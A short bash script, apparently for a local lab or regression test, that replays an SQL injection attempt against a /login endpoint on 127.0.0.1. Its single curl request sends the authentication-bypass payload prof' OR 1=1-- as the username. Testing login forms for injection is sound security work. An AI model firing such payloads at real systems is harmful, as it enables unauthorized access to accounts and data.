#!/usr/bin/env bash
set -euo pipefail

TARGET_URL="${1:-http://127.0.0.1:8081}"

echo "[*] Rejeu tentative SQLi sur ${TARGET_URL}/login..."

curl -s -X POST "${TARGET_URL}/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"prof'\'' OR 1=1--","password":"wrong"}' || true

echo ""
